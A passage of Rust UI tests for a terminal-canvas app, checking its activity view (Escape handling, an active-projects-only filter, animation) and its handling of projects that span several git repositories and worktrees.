fn the_activity_view_under_a_window_leaves_escape_and_its_shortcut_to_the_window() {
    let dir = temp_dir("activity-dialog");
    let mut h = harness(&dir);
    agent_at_work(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    // The settings over the view: Escape closes them, not the view.
    h.get_by_label("Réglages").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Fermer les réglages").is_some(), "the settings are open");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open, "the window's Escape");
    // Their checkbox: the view stops moving.
    if h.query_by_label("Fermer les réglages").is_none() {
        h.get_by_label("Réglages").click();
        steps(&mut h, 3);
    }
    h.get_by_label("Animer la vue Activité").click();
    steps(&mut h, 3);
    assert!(!h.state().world.settings.animate_activity);
    // Ctrl+Shift+A under the window: nothing.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert!(h.state().world.activity_open, "not closed from under a window");
}

#[test]
fn the_activity_view_can_show_only_the_active_projects_and_keeps_the_choice() {
    let dir = temp_dir("activity-only-active");
    {
        let mut h = harness(&dir);
        let busy = add_project(&mut h, "busy", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
        let quiet = add_project(&mut h, "quiet", Rect::from_min_size(pos2(0.0, 4000.0), Vec2::new(1400.0, 500.0)));
        let worker = agent_in(&mut h, &busy, "worker", TermStatus::Running);
        agent_in(&mut h, &quiet, "sleeper", TermStatus::Idle);
        add_project(&mut h, "empty", Rect::from_min_size(pos2(0.0, 8000.0), Vec2::new(1400.0, 500.0)));
        ctrl_shift(&h, Key::A);
        steps(&mut h, 5);
        for p in ["busy", "quiet", "empty"] {
            assert!(h.query_by_label(&format!("Projet {p}")).is_some(), "{p}: all shown by default");
        }
        h.get_by_label("Projets actifs seulement").click();
        steps(&mut h, 5);
        assert!(h.state().world.settings.activity_only_active);
        assert!(h.query_by_label("Projet busy").is_some());
        assert!(h.query_by_label("Projet quiet").is_none() && h.query_by_label("Projet empty").is_none(), "hidden");
        assert!(h.query_by_label("2 projets masqués").is_some(), "the column says how many are hidden");
        // Its agent done: nothing is active, the view says so, with the way back.
        set_status(&mut h, &worker, TermStatus::Idle);
        steps(&mut h, 5);
        assert!(h.query_by_label(i18n::t().activity_nothing_active).is_some());
        h.get_by_label("Afficher tous les projets").click();
        steps(&mut h, 5);
        assert!(!h.state().world.settings.activity_only_active);
        assert!(h.query_by_label("Projet quiet").is_some());
        h.get_by_label("Projets actifs seulement").click();
        steps(&mut h, 3);
        h.state_mut().save_now();
    }
    // After a restart, the choice is kept.
    let mut h = harness(&dir);
    steps(&mut h, 3);
    assert!(h.state().world.settings.activity_only_active);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 5);
    assert!(h.query_by_label(i18n::t().activity_nothing_active).is_some(), "nothing at work yet after a restart");
    // A quiet project that just did something is active for a while.
    use tcanvas::features::activity::graph::{ActivityInput, Target};
    let sleeper = h.state().world.cards.iter().find(|c| c.name.as_deref() == Some("sleeper")).map(|c| c.id.clone()).unwrap();
    set_status(&mut h, &sleeper, TermStatus::Idle);
    agent_info(&mut h, &sleeper, |i| i.command = Some("claude".into()));
    h.state_mut().activity.feed(ActivityInput::Tool { delegated: None, failed: false, subagent_kind: None, card: sleeper, subagent: None, tool: "Read".into(), target: Target::File("a.rs".into()) });
    steps(&mut h, 3);
    assert!(h.query_by_label("Projet quiet").is_some());
    assert!(h.query_by_label("Projet busy").is_none());
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn only_the_active_projects_share_the_whole_room() {
    let dir = temp_dir("activity-only-active-centered");
    let mut h = harness(&dir);
    let quiet = add_project(&mut h, "quiet", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    let busy = add_project(&mut h, "busy", Rect::from_min_size(pos2(0.0, 4000.0), Vec2::new(1400.0, 500.0)));
    agent_in(&mut h, &quiet, "sleeper", TermStatus::Idle);
    agent_in(&mut h, &busy, "worker", TermStatus::Running);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 60);
    let hub = |h: &Harness<'_, App>, p: &str| h.get_by_label(&format!("Projet {p}")).rect().center();
    // All shown: the first project took the middle, the other a place of its own, away from it.
    let (middle, own) = (hub(&h, "quiet"), hub(&h, "busy"));
    assert!((middle.x - own.x).abs() > 100.0, "{middle:?} {own:?}");
    // Only the active one: it glides to the middle of the room, alone.
    h.get_by_label("Projets actifs seulement").click();
    steps(&mut h, 2);
    let gliding = hub(&h, "busy");
    assert!((gliding.x - own.x).abs() < (middle.x - own.x).abs() - 1.0, "on its way: {gliding:?}");
    steps(&mut h, 120);
    let centered = hub(&h, "busy");
    assert!((centered.x - middle.x).abs() < 2.0, "in the middle: {centered:?}, the middle {middle:?}");
    // All again: each back to its own place.
    h.get_by_label("Projets actifs seulement").click();
    steps(&mut h, 120);
    assert!((hub(&h, "busy") - own).length() < 2.0 && (hub(&h, "quiet") - middle).length() < 2.0);
    // Still (no animation): there at once.
    let settings = h.state().world.settings.clone();
    h.state_mut().dispatch(vec![Event::SetSettings(tcanvas::features::settings::Settings { animate_activity: false, ..settings })]);
    steps(&mut h, 2);
    h.get_by_label("Projets actifs seulement").click();
    steps(&mut h, 3);
    assert!((hub(&h, "busy").x - middle.x).abs() < 2.0);
    std::fs::remove_dir_all(dir).unwrap();
}

#[test]
fn only_active_projects_in_english() {
    let dir = temp_dir("activity-only-active-en");
    let mut h = harness_in(&dir, Lang::En);
    let id = card_with_prompt(&mut h, "fix");
    set_status(&mut h, &id, TermStatus::Idle);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    h.get_by_label("Only active projects").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("No project is active right now.").is_some());
    assert!(h.query_by_label("Show all projects").is_some());
}

#[test]
fn escape_closes_a_menu_over_the_activity_view_before_the_view() {
    let dir = temp_dir("activity-popup");
    let mut h = harness(&dir);
    agent_at_work(&mut h);
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    let row = h.get_by_label_contains(&project_row("terminals")).rect().center();
    right_click_at(&mut h, row);
    assert!(egui::Popup::is_any_open(&h.ctx), "the project's menu");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(!egui::Popup::is_any_open(&h.ctx));
    assert!(h.state().world.activity_open, "the menu's Escape");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open, "then the view's");
}

#[test]
fn opening_the_activity_view_gives_up_a_terminal_waiting_for_its_place() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("activity-pending");
    let mut h = harness(&dir);
    agent_at_work(&mut h);
    let mut settings = h.state().world.settings.clone();
    settings.placement = Placement::Ask;
    h.state_mut().dispatch(vec![Event::SetSettings(settings)]);
    let before = h.state().world.cards.len();
    ctrl_shift(&h, Key::N);
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place(), "the zones show");
    // Ctrl+Shift+A waits under them (a window the user is in); the rail's entry is at hand.
    h.get_by_label("Activité").click();
    steps(&mut h, 3);
    assert!(h.state().world.activity_open);
    assert!(!h.state().cards.asking_place() && !h.state().cards.arranging(), "given up, as with Escape");
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    assert_eq!(h.state().world.cards.len(), before, "no terminal made behind the view");
}

// --- A project whose folder holds several repositories ---

const SHOP_API: &str = "/home/me/shop/shop-api";
const SHOP_WEB: &str = "/home/me/shop/shop-web";

fn repo_key(path: &str) -> String {
    tcanvas::shell::repo::key("p-shop", path)
}

/// The changes of the folder `/home/me/shop`, outside git: its `repos`.
fn shop_repos(repos: &[&str]) -> Event {
    let AgentEvent::Changes(set) = changes("p-shop", &[]) else { unreachable!() };
    Event::Agent(AgentEvent::Changes(protocol::ChangeSet { root: Some("/home/me/shop".into()), git: false, branch: None, repos: repos.iter().map(|r| r.to_string()).collect(), ..set }))
}

/// The worktrees of one of them: its checkout, and a linked one on `feat/login`.
fn repo_worktrees(path: &str) -> Event {
    let Event::Agent(AgentEvent::Worktrees(mut list)) = shop_worktrees(&repo_key(path)) else { unreachable!() };
    list.repo = Some(path.into());
    list.worktrees.truncate(2);
    list.worktrees[0].path = path.into();
    list.worktrees[1].path = format!("{path}/.claude/worktrees/login");
    list.worktrees[1].branch = Some("feat/login".into());
    Event::Agent(AgentEvent::Worktrees(list))
}

/// The project "shop" open on a folder of two repositories, a coding agent in it. Returns its card.
fn shop_of_repos(h: &mut Harness<'_, App>) -> String {
    let id = add_project(h, "shop", Rect::from_min_size(Pos2::ZERO, Vec2::new(1400.0, 500.0)));
    h.state_mut().world.projects[0].cwd = Some("/home/me/shop".into());
    let card = add_card(h, "claude", pos2(40.0, 40.0));
    h.state_mut().dispatch(vec![Event::EnterSpace(id)]);
    steps(h, 3);
    h.state_mut().dispatch(vec![shop_repos(&[SHOP_API, SHOP_WEB])]);
    steps(h, 3);
    let key = |path: &str, file: &str| worktree_changes(&repo_key(path), path, "main", file);
    h.state_mut().dispatch(vec![key(SHOP_API, "clients.rs"), key(SHOP_WEB, "page.svelte"), repo_worktrees(SHOP_API), repo_worktrees(SHOP_WEB)]);
    steps(h, 3);
    card
}

/// The button of a repository in the header.
fn repo_button(h: &Harness<'_, App>, name: &str) -> Rect {
    let header = header_rect(h);
    h.query_all_by_label_contains(&format!("Dépôt {name}")).map(|n| n.rect()).find(|r| header.contains(r.center())).unwrap_or_else(|| panic!("no button for {name}"))
}

#[test]
fn a_folder_of_repositories_shows_each_ones_branch_and_all_their_changes() {
    let dir = temp_dir("several-repos");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let sent = h.state().agent_sent();
    for path in [SHOP_API, SHOP_WEB] {
        assert!(sent.contains(&protocol::AgentCmd::Watch { key: repo_key(path), path: path.into() }), "watched on its own");
    }
    let (api, web) = (repo_button(&h, "shop-api"), repo_button(&h, "shop-web"));
    assert!(api.max.x < web.min.x);

    h.state_mut().dispatch(vec![Event::ShowChanges]);
    steps(&mut h, 3);
    for file in ["Fichier modifié clients.rs dans shop-api", "Fichier modifié page.svelte dans shop-web"] {
        assert!(h.query_by_label(file).is_some(), "{file}");
    }
    // A file is asked of its own repository, and the diff says which.
    h.get_by_label("Fichier modifié clients.rs dans shop-api").click();
    steps(&mut h, 3);
    assert!(h.state().agent_sent().contains(&protocol::AgentCmd::Diff { key: repo_key(SHOP_API), file: "clients.rs".into() }));
    assert!(h.query_by_label("shop-api · Non commité").is_some());

    // One alone, then all again.
    h.get_by_label("shop-web").click();
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("clients.rs").is_none());
    assert!(h.query_by_label("Fichier modifié page.svelte").is_some());
    h.get_by_label("Tous").click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Fichier modifié clients.rs dans shop-api").is_some());
}

#[test]
fn worktree_actions_go_to_the_repository_they_were_asked_on() {
    use protocol::AgentCmd;
    let dir = temp_dir("several-repos-actions");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let at = repo_button(&h, "shop-web").center();
    click_at(&mut h, at);
    steps(&mut h, 3);
    // The other repository's menu is closed: one worktree "login" on screen.
    h.get_by_label("login").click();
    steps(&mut h, 3);
    let login = format!("{SHOP_WEB}/.claude/worktrees/login");
    assert!(h.state().agent_sent().contains(&AgentCmd::Watch { key: repo_key(&login), path: login }));
    assert_eq!(h.state().world.viewed_worktrees.keys().collect::<Vec<_>>(), [&repo_key(SHOP_WEB)]);

    let at = repo_button(&h, "shop-web").center();
    click_at(&mut h, at);
    steps(&mut h, 3);
    h.get_by_label("Nouveau worktree…").click();
    steps(&mut h, 5);
    assert!(h.query_by_label("Nouveau worktree dans shop-web").is_some());
    let planned: Vec<String> = h.state().agent_sent().iter().filter_map(|c| if let AgentCmd::PlanWorktree { key, .. } = c { Some(key.clone()) } else { None }).collect();
    assert!(!planned.is_empty() && planned.iter().all(|k| *k == repo_key(SHOP_WEB)), "{planned:?}");
}

#[test]
fn a_terminal_opens_in_the_whole_folder_or_in_a_repository() {
    let dir = temp_dir("several-repos-terminals");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let menu = "Commandes du projet shop";
    let folders = |h: &Harness<'_, App>| h.state().world.cards.iter().skip(1).map(|c| c.cwd.clone().unwrap_or_default()).collect::<Vec<_>>();
    h.get_by_label(menu).click();
    steps(&mut h, 3);
    h.get_by_label("Tout le dossier").click();
    steps(&mut h, 3);
    assert_eq!(folders(&h), ["/home/me/shop"]);
    h.get_by_label(menu).click();
    steps(&mut h, 3);
    h.get_by_label("Un Claude par dépôt").click();
    steps(&mut h, 3);
    assert_eq!(folders(&h), ["/home/me/shop", SHOP_API, SHOP_WEB]);
    let last = h.state().world.cards.last().unwrap().id.clone();
    assert_eq!(h.state().world.focused, Some(last), "made by hand: the keyboard goes there");
}

#[test]
fn a_repository_picked_is_where_new_terminals_open() {
    let dir = temp_dir("several-repos-pick");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let last = |h: &Harness<'_, App>| h.state().world.cards.last().unwrap().cwd.clone().unwrap_or_default();
    let new_terminal = |h: &mut Harness<'_, App>| {
        ctrl_shift(h, Key::N);
        steps(h, 3);
    };
    new_terminal(&mut h);
    assert_eq!(last(&h), "/home/me/shop", "none picked");
    // "Follow" chooses what the panel shows, never where terminals open.
    h.state_mut().dispatch(vec![worktree_changes(&repo_key(SHOP_WEB), SHOP_WEB, "main", "other.svelte")]);
    new_terminal(&mut h);
    assert_eq!(last(&h), "/home/me/shop");

    // In the header: its menu opens too.
    let at = repo_button(&h, "shop-api").center();
    click_at(&mut h, at);
    steps(&mut h, 3);
    assert!(h.query_by_label("Nouveau worktree…").is_some());
    new_terminal(&mut h);
    assert_eq!(last(&h), SHOP_API);
    assert!(h.query_by_label_contains("Dépôt shop-api").is_some_and(|n| label_of(&n).contains("les nouveaux terminaux s'y ouvrent")));
    // The button, and a place said in its arrow's menu.
    h.get_by_label("Terminal").click();
    steps(&mut h, 3);
    assert_eq!(last(&h), SHOP_API);
    h.state_mut().dispatch(vec![Event::NewCardAt(tcanvas::features::tiles::Place::At(tcanvas::features::tiles::Spot::Tab))]);
    steps(&mut h, 3);
    assert_eq!(last(&h), SHOP_API);

    // In the rail; then the project's row brings the whole folder back.
    h.get_by_label_contains("Changements de shop-web").click();
    steps(&mut h, 3);
    new_terminal(&mut h);
    assert_eq!(last(&h), SHOP_WEB);
    h.get_by_label("Commandes du projet shop").click();
    steps(&mut h, 3);
    h.get_by_label("Tout le dossier").click();
    steps(&mut h, 3);
    assert_eq!(last(&h), "/home/me/shop", "said for this one");
    new_terminal(&mut h);
    assert_eq!(last(&h), SHOP_WEB, "still picked");
    h.get_by_label_contains("Ouvrir le projet shop").click();
    steps(&mut h, 3);
    new_terminal(&mut h);
    assert_eq!(last(&h), "/home/me/shop");

    // Hidden while picked: the whole folder.
    h.state_mut().dispatch(vec![Event::PickRepo(repo_key(SHOP_WEB))]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::ShowRepo { project: "p-shop".into(), path: SHOP_WEB.into(), shown: false }]);
    steps(&mut h, 3);
    new_terminal(&mut h);
    assert_eq!(last(&h), "/home/me/shop");
}

#[test]
fn only_a_click_on_a_repository_picks_it() {
    let dir = temp_dir("several-repos-not-picked");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let picked = |h: &Harness<'_, App>| h.state().world.active_repo("p-shop").cloned();
    let last = |h: &Harness<'_, App>| h.state().world.cards.last().unwrap().cwd.clone().unwrap_or_default();
    let login = format!("{SHOP_WEB}/.claude/worktrees/login");
    // A review, and the line that says who works where, only change what the tab shows.
    for ev in [Event::ReviewWorktree { project: repo_key(SHOP_WEB), path: login.clone() }, Event::ShowWork { repo: repo_key(SHOP_WEB), path: login.clone() }] {
        h.state_mut().dispatch(vec![ev]);
        steps(&mut h, 3);
        assert_eq!(picked(&h), None);
        ctrl_shift(&h, Key::N);
        steps(&mut h, 3);
        assert_eq!(last(&h), "/home/me/shop");
    }

    // Picked, with one of its worktrees on screen: there.
    h.state_mut().dispatch(vec![Event::PickRepo(repo_key(SHOP_WEB)), Event::ViewWorktree(repo_key(SHOP_WEB), Some(login.clone()))]);
    steps(&mut h, 3);
    ctrl_shift(&h, Key::N);
    steps(&mut h, 3);
    assert_eq!(last(&h), login);
    // One that opens by itself keeps its own folder.
    h.state_mut().dispatch(vec![Event::NewCard { project: Some("p-shop".into()), command: None, setup: None, cwd: Some("/elsewhere".into()) }]);
    steps(&mut h, 3);
    assert_eq!(last(&h), "/elsewhere");

    // The way out of the activity view through the rail, and a double click from another project, keep it.
    ctrl_shift(&h, Key::A);
    steps(&mut h, 3);
    h.get_by_label_contains("Ouvrir le projet shop").click();
    steps(&mut h, 3);
    assert!(!h.state().world.activity_open);
    assert_eq!(picked(&h), Some(repo_key(SHOP_WEB)));
    let blog = add_project(&mut h, "blog", Rect::from_min_size(pos2(2000.0, 0.0), Vec2::new(500.0, 300.0)));
    h.state_mut().dispatch(vec![Event::EnterSpace(blog)]);
    steps(&mut h, 60);
    let at = h.get_by_label_contains("Ouvrir le projet shop").rect().center();
    click_at(&mut h, at);
    click_at(&mut h, at);
    steps(&mut h, 3);
    assert_eq!(picked(&h), Some(repo_key(SHOP_WEB)), "kept across projects, and by a double click");

    // In a very narrow window, "+n repositories" says which one; the collapsed rail's square unpicks it.
    h.set_size(Vec2::new(560.0, 700.0));
    steps(&mut h, 4);
    h.get_by_label("+2 dépôts").click();
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("s'y ouvrent").is_some());
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    h.get_by_label_contains("Ouvrir le projet shop").click();
    steps(&mut h, 3);
    assert_eq!(picked(&h), None, "the square of the collapsed rail");
    h.set_size(Vec2::new(1400.0, 900.0));
    h.state_mut().dispatch(vec![Event::PickRepo(repo_key(SHOP_WEB))]);
    steps(&mut h, 60);

    // Its menu says the way back.
    let at = repo_button(&h, "shop-web").center();
    click_at(&mut h, at);
    steps(&mut h, 3);
    h.get_by_label("Revenir à tout le dossier").click();
    steps(&mut h, 3);
    assert_eq!(picked(&h), None);
}

#[test]
fn a_second_click_on_a_commit_folds_it() {
    let dir = temp_dir("commit-fold");
    let mut h = harness(&dir);
    shop_group(&mut h);
    let AgentEvent::Changes(set) = changes("p-shop", &[]) else { unreachable!() };
    let commit = |sha: &str, summary: &str| protocol::CommitInfo { sha: sha.repeat(40), summary: summary.into(), author: "me".into(), time: 10 };
    let set = protocol::ChangeSet { commits: vec![commit("a", "Totals"), commit("b", "Taxes")], ..set };
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Changes(set.clone())), Event::ShowChanges]);
    steps(&mut h, 3);
    let selected = |h: &Harness<'_, App>| h.state().changes.selected_target("p-shop").cloned();
    h.get_by_label("Commit Taxes").click();
    steps(&mut h, 3);
    assert!(matches!(selected(&h), Some(tcanvas::features::changes::Target::Commit { sha, .. }) if sha.starts_with('b')));
    h.get_by_label("Commit Taxes").click();
    steps(&mut h, 3);
    assert_eq!(selected(&h), None);
    // It stays folded when the agent sends the changes again; a third click unfolds it.
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::Changes(set))]);
    steps(&mut h, 3);
    assert_eq!(selected(&h), None);
    h.get_by_label("Commit Taxes").click();
    steps(&mut h, 3);
    assert!(selected(&h).is_some());
}

#[test]
fn the_repository_picked_holds_for_commands_zones_and_full_screen() {
    use tcanvas::features::settings::Placement;
    let dir = temp_dir("several-repos-pick-placed");
    let mut h = harness_in(&dir, Lang::En);
    let agent = shop_of_repos(&mut h);
    let last = |h: &Harness<'_, App>| h.state().world.cards.last().unwrap().clone();
    // A window whose rail shows collapsed: the header picks.
    h.set_size(Vec2::new(900.0, 700.0));
    steps(&mut h, 3);
    let api = |h: &Harness<'_, App>| h.get_by_label_contains("Repository shop-api").rect();
    let at = api(&h).center();
    click_at(&mut h, at);
    steps(&mut h, 3);
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    assert!(label_of(&h.get_by_label_contains("Repository shop-api")).contains("new terminals open there"));
    assert!(header_rect(&h).contains_rect(api(&h)));

    // "Choose each time", a project's command: the folder is the one picked when it was asked for.
    h.state_mut().world.settings.placement = Placement::Ask;
    h.state_mut().world.projects[0].templates = vec![tcanvas::shell::world::CommandTemplate { name: "Tests".into(), command: "cargo test".into(), task: false }];
    let n = h.state().world.cards.len();
    h.get_by_label("Commands of project shop").click();
    steps(&mut h, 3);
    h.get_by_label("Tests").click();
    steps(&mut h, 3);
    assert!(h.state().cards.asking_place());
    h.state_mut().dispatch(vec![Event::PickRepo(repo_key(SHOP_WEB))]);
    steps(&mut h, 3);
    h.get_by_label("As a tab here").click();
    steps(&mut h, 3);
    assert_eq!((h.state().world.cards.len(), last(&h).cwd.as_deref()), (n + 1, Some(SHOP_API)));

    // Next to a terminal full screen: it leaves full screen, in the repository picked.
    h.state_mut().world.settings.placement = Placement::Split;
    h.state_mut().dispatch(vec![Event::ToggleFullScreen(agent)]);
    steps(&mut h, 3);
    assert!(h.state().world.projects[0].tiles.full_screen.is_some());
    ctrl_shift(&h, Key::N);
    steps(&mut h, 3);
    assert_eq!(last(&h).cwd.as_deref(), Some(SHOP_WEB));
    assert_eq!((h.state().world.projects[0].tiles.full_screen.clone(), h.state().world.focused.clone()), (None, Some(last(&h).id)));
}

#[test]
fn a_repository_is_added_without_relinking_the_folder() {
    use protocol::AgentCmd;
    use protocol::add_repo::NewRepo;
    let dir = temp_dir("add-repo");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let open = |h: &mut Harness<'_, App>| {
        h.get_by_label(&project_menu("shop")).click();
        steps(h, 3);
        h.get_by_label("Ajouter un dépôt…").click();
        steps(h, 5);
    };
    let asked = |h: &Harness<'_, App>| {
        h.state().agent_sent().iter().filter_map(|c| if let AgentCmd::AddRepo { id, folder, repo } = c { Some((*id, folder.clone(), repo.clone())) } else { None }).collect::<Vec<_>>()
    };

    // A new one, in the project's folder: said before it is made.
    open(&mut h);
    h.event(egui::Event::Text("shop-site".into()));
    steps(&mut h, 3);
    assert!(h.query_by_label("Il ira dans /home/me/shop/shop-site").is_some());
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    let (id, folder, repo) = asked(&h).pop().expect("asked");
    assert_eq!((folder.as_str(), repo), ("/home/me/shop", NewRepo::Create { name: "shop-site".into() }));
    // Refused: said there, to try again.
    let path = "/home/me/shop/shop-site";
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::RepoAdded { id, path: None, problem: Some(protocol::Problem::RepositoryExists { path: path.into() }) })]);
    steps(&mut h, 3);
    assert!(h.query_by_label_contains("il y a déjà un dépôt").is_some());
    h.get_by_label("Créer").click();
    steps(&mut h, 3);
    let (id, ..) = asked(&h).pop().unwrap();
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::RepoAdded { id, path: Some(path.into()), problem: None })]);
    steps(&mut h, 3);
    assert!(h.query_by_label("Ajouter un dépôt à shop").is_none(), "closed");
    let p = &h.state().world.projects[0];
    assert_eq!((p.cwd.as_deref(), p.added_repos.len()), (Some("/home/me/shop"), 0), "in its folder: the agent finds it");

    // A clone, the dialog closed meanwhile: a toast says how it went.
    open(&mut h);
    h.get_by_label("Cloner").click();
    steps(&mut h, 3);
    h.event(egui::Event::Text("me/shop-docs".into()));
    steps(&mut h, 3);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    let (id, _, repo) = asked(&h).pop().unwrap();
    assert_eq!(repo, NewRepo::Clone { url: "https://github.com/me/shop-docs.git".into(), name: "shop-docs".into() });
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::Agent(AgentEvent::RepoAdded { id, path: None, problem: Some(protocol::Problem::GitFailed { detail: "not found".into() }) })]);
    steps(&mut h, 3);
    assert!(h.query_all_by_label_contains("shop-docs non ajouté").next().is_some());
}

#[test]
fn a_repository_from_elsewhere_joins_a_single_one_and_leaves_again() {
    use protocol::{AgentCmd, DirListing};
    let dir = temp_dir("add-repo-elsewhere");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![worktree_changes("p-shop", "/home/me/shop", "main", "front.rs"), shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    // From the folder's own picker, where one would relink by mistake.
    h.get_by_label("Dossier du projet shop").click();
    steps(&mut h, 3);
    h.get_by_label("Ajouter plutôt un dépôt à ce projet…").click();
    steps(&mut h, 5);
    h.get_by_label("Déjà ici…").click();
    steps(&mut h, 3);
    let listing = |path: &str, git: bool| {
        Event::Agent(AgentEvent::DirListing(DirListing {
            request: "/home/me".into(),
            path: Some(path.into()),
            parent: Some("/home".into()),
            git,
            worktree: false,
            held: false,
            dirs: vec![],
            error: None,
        }))
    };
    assert!(h.state().agent_sent().contains(&AgentCmd::ListDir { path: "/home/me".into() }), "beside the project's");
    h.state_mut().dispatch(vec![listing("/home/me/site", true)]);
    steps(&mut h, 3);
    h.get_by_label("Ajouter ce dépôt").click();
    steps(&mut h, 3);
    let (own, site) = (repo_key("/home/me/shop"), repo_key("/home/me/site"));
    assert_eq!(h.state().world.repos("p-shop"), [own.clone(), site.clone()]);
    assert_eq!(h.state().world.projects[0].cwd.as_deref(), Some("/home/me/shop"));
    for (key, path) in [(&own, "/home/me/shop"), (&site, "/home/me/site")] {
        assert!(h.state().agent_sent().contains(&AgentCmd::Watch { key: key.clone(), path: path.into() }));
    }
    h.state_mut().dispatch(vec![worktree_changes(&own, "/home/me/shop", "main", "front.rs"), worktree_changes(&site, "/home/me/site", "main", "index.html"), Event::ShowChanges]);
    steps(&mut h, 3);
    repo_button(&h, "shop");
    repo_button(&h, "site");
    assert_eq!(h.state().world.change_counts["p-shop"], 2, "its own files once");
    assert!(h.query_by_label("Hors des dépôts").is_none());

    // Kept after a restart, then taken out: a single repository again.
    h.state_mut().save_now();
    drop(h);
    let mut h = harness(&dir);
    steps(&mut h, 3);
    assert_eq!(h.state().world.projects[0].added_repos, ["/home/me/site"]);
    h.state_mut().dispatch(vec![worktree_changes("p-shop", "/home/me/shop", "main", "front.rs"), shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    assert_eq!(h.state().world.repos("p-shop").len(), 2);
    h.state_mut().dispatch(vec![Event::RemoveRepo { project: "p-shop".into(), path: "/home/me/site".into() }]);
    steps(&mut h, 3);
    assert!(h.state().world.repos("p-shop").is_empty());
    assert_eq!(h.state().world.change_counts["p-shop"], 1);
    assert!(h.query_by_label_contains("Branche main").is_some(), "its branch button is back");
}

#[test]
fn relinking_keeps_the_repositories_added_and_watches_them_again() {
    use protocol::AgentCmd;
    let dir = temp_dir("add-repo-relink");
    let mut h = harness_in(&dir, Lang::En);
    shop_of_repos(&mut h);
    h.state_mut().dispatch(vec![Event::AddRepo { project: "p-shop".into(), path: "/home/me/site".into() }]);
    steps(&mut h, 3);
    let site = repo_key("/home/me/site");
    assert!(h.state().world.repos("p-shop").contains(&site));
    let before = h.state().agent_sent().len();
    h.state_mut().dispatch(vec![Event::SetProjectCwd("p-shop".into(), Some("/home/me/other".into()))]);
    steps(&mut h, 3);
    let sent = &h.state().agent_sent()[before..];
    let at = |c: &AgentCmd| sent.iter().position(|s| s == c);
    let (gone, back) = (at(&AgentCmd::Unwatch { key: site.clone() }), at(&AgentCmd::Watch { key: site.clone(), path: "/home/me/site".into() }));
    assert!(gone.is_some() && gone < back, "{sent:?}");
    assert_eq!(h.state().world.repos("p-shop"), [site]);
    h.get_by_label(&project_menu("shop")).click();
    steps(&mut h, 3);
    assert!(h.query_by_label("Add a repository…").is_some());
}

#[test]
fn adding_a_repository_says_what_became_of_it() {
    use protocol::AgentCmd;
    let dir = temp_dir("add-repo-lost");
    let mut h = harness(&dir);
    shop_of_repos(&mut h);
    let ask = |h: &mut Harness<'_, App>, name: &str| {
        h.get_by_label(&project_menu("shop")).click();
        steps(h, 3);
        h.get_by_label("Ajouter un dépôt…").click();
        steps(h, 5);
        h.event(egui::Event::Text(name.into()));
        steps(h, 3);
        h.key_press(Key::Enter);
        steps(h, 3);
    };
    let count = |h: &Harness<'_, App>| h.state().agent_sent().iter().filter(|c| matches!(c, AgentCmd::AddRepo { .. })).count();
    // One closed meanwhile, one still open, when the agent stops.
    ask(&mut h, "first");
    h.key_press(Key::Escape);
    steps(&mut h, 3);
    ask(&mut h, "bad/name");
    assert_eq!(count(&h), 1, "refused as it is typed");
    // The field kept the keyboard.
    for _ in 0.."/name".len() {
        h.key_press(Key::Backspace);
    }
    steps(&mut h, 2);
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(count(&h), 2);
    h.state_mut().dispatch(vec![Event::AgentLost]);
    steps(&mut h, 3);
    assert!(h.query_all_by_label_contains("L'agent s'est arrêté avant de répondre").count() >= 1, "in the dialog");
    // Enter again, without a click.
    h.key_press(Key::Enter);
    steps(&mut h, 3);
    assert_eq!(count(&h), 3);
    h.key_press(Key::Escape);
    steps(&mut h, 3);

    // A linked worktree chosen by hand joins, even right inside the folder: the agent would not tell it.
    h.state_mut().dispatch(vec![Event::AddRepo { project: "p-shop".into(), path: "/home/me/shop/shop-api-tax".into() }]);
    steps(&mut h, 3);
    assert!(h.state().world.repos("p-shop").contains(&repo_key("/home/me/shop/shop-api-tax")));
}

#[test]
fn adding_a_repository_while_one_worktree_is_shown_lists_them_all() {
    let dir = temp_dir("add-repo-narrow");
    let mut h = harness(&dir);
    shop_group(&mut h);
    h.state_mut().dispatch(vec![worktree_changes("p-shop", "/home/me/shop", "main", "front.rs"), shop_worktrees("p-shop")]);
    steps(&mut h, 3);
    h.state_mut().dispatch(vec![Event::ViewWorktree("p-shop".into(), Some("/home/me/shop/.claude/worktrees/invoices".into()))]);
    steps(&mut h, 3);
